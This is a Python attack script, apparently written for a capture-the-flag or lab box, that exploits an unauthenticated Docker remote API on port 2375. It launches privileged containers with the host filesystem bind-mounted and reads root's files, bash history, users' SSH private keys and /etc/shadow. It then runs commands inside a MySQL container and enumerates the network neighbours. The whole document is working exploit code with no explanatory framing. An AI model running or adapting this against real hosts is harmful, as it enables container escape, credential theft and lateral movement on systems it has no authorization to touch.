#!/usr/bin/env python3
"""Docker 2375 - extract flags and final data"""
import os
import json, urllib.request, time, base64

BASE = os.environ.get("DOCKER_API_BASE", "http://127.0.0.1:2375")
NGINX_IMG = "nginx:alpine"

def api(method, path, data=None):
    req = urllib.request.Request(f"{BASE}{path}", method=method)
    if data is not None:
        req.data = json.dumps(data).encode()
        req.add_header("Content-Type", "application/json")
    with urllib.request.urlopen(req, timeout=15) as r:
        return r.read()

def mount_exec(cmd_list):
    config = {
        "Image": NGINX_IMG,
        "Cmd": cmd_list,
        "HostConfig": {"Binds": ["/:/host:ro"], "Privileged": True}
    }
    try:
        new_c = json.loads(api("POST", "/containers/create", config))
        new_id = new_c.get("Id","")
        if not new_id: return f"FAIL: {new_c}"
        api("POST", f"/containers/{new_id}/start")
        time.sleep(2)
        api("POST", f"/containers/{new_id}/wait")
        logs = api("GET", f"/containers/{new_id}/logs?stdout=1&stderr=1")
        api("DELETE", f"/containers/{new_id}?force=true")
        text = logs.decode("utf-8","replace")
        out = []
        for line in text.split("\n"):
            if len(line) > 8:
                out.append(line[8:])
            else:
                out.append(line)
        return "\n".join(out)
    except Exception as e:
        return f"ERROR: {e}"

# 1. Get flag4.txt
print("=== flag4.txt ===")
print(mount_exec(["/bin/sh", "-c", "cat /host/root/flag4.txt 2>/dev/null"]))

# 2. Get manage.sh (startup scripts)
print("\n=== manage.sh ===")
print(mount_exec(["/bin/sh", "-c", "cat /host/root/manage.sh 2>/dev/null"]))

# 3. Get start_vnc.sh
print("\n=== start_vnc.sh ===")
print(mount_exec(["/bin/sh", "-c", "cat /host/root/start_vnc.sh 2>/dev/null"]))

# 4. Check michael and steven home directories
print("\n=== Michael home ===")
print(mount_exec(["/bin/sh", "-c", "ls -la /host/home/michael/ 2>&1"]))
print("\n=== Steven home ===")
print(mount_exec(["/bin/sh", "-c", "ls -la /host/home/steven/ 2>&1"]))

# 5. Get full bash history
print("\n=== Full bash history ===")
print(mount_exec(["/bin/sh", "-c", "cat /host/root/.bash_history 2>/dev/null"]))

# 6. Check for user SSH keys
print("\n=== User SSH keys ===")
print(mount_exec(["/bin/sh", "-c", "cat /host/home/michael/.ssh/id_rsa 2>/dev/null; echo '--michael-authorized--'; cat /host/home/michael/.ssh/authorized_keys 2>/dev/null"]))
print(mount_exec(["/bin/sh", "-c", "cat /host/home/steven/.ssh/id_rsa 2>/dev/null; echo '--steven-authorized--'; cat /host/home/steven/.ssh/authorized_keys 2>/dev/null"]))

# 7. Get /etc/shadow full
print("\n=== Full /etc/shadow ===")
print(mount_exec(["/bin/sh", "-c", "cat /host/etc/shadow 2>/dev/null"]))

# 8. Get MySQL data from container
print("\n=== MySQL from container ===")
cs = json.loads(api("GET", "/containers/json"))
mysql = [c["Id"] for c in cs if "mysql" in c["Image"]]
if mysql:
    mid = mysql[0]
    print(f"MySQL container: {mid[:12]}")
    create = json.loads(api("POST", f"/containers/{mid}/exec", {"Cmd": ["mysql", "-u", "root", "-e", "SHOW DATABASES"], "AttachStdout": True}))
    eid = create.get("Id","")
    if eid:
        sock = json.dumps({"Detach": False, "Tty": False}).encode()
        req = urllib.request.Request(f"{BASE}/exec/{eid}/start", data=sock, method="POST")
        req.add_header("Content-Type", "application/json")
        raw = urllib.request.urlopen(req, timeout=10).read()
        out = []
        while len(raw) > 8:
            pl = int.from_bytes(raw[4:8], "big")
            out.append(raw[8:8+pl].decode("utf-8","replace"))
            raw = raw[8+pl:]
        print("".join(out))

# 9. Check Docker bridge for other hosts
print("\n=== ARP/Neighbors ===")
print(mount_exec(["/bin/sh", "-c", "cat /proc/net/arp 2>/dev/null; echo '---'; ip neigh 2>/dev/null"]))

# 10. Get interfaces (the real ones with carrier)
print("\n=== Network interfaces (detailed) ===")
print(mount_exec(["/bin/sh", "-c", "ip link show 2>/dev/null; echo '---'; cat /proc/net/dev 2>/dev/null"]))
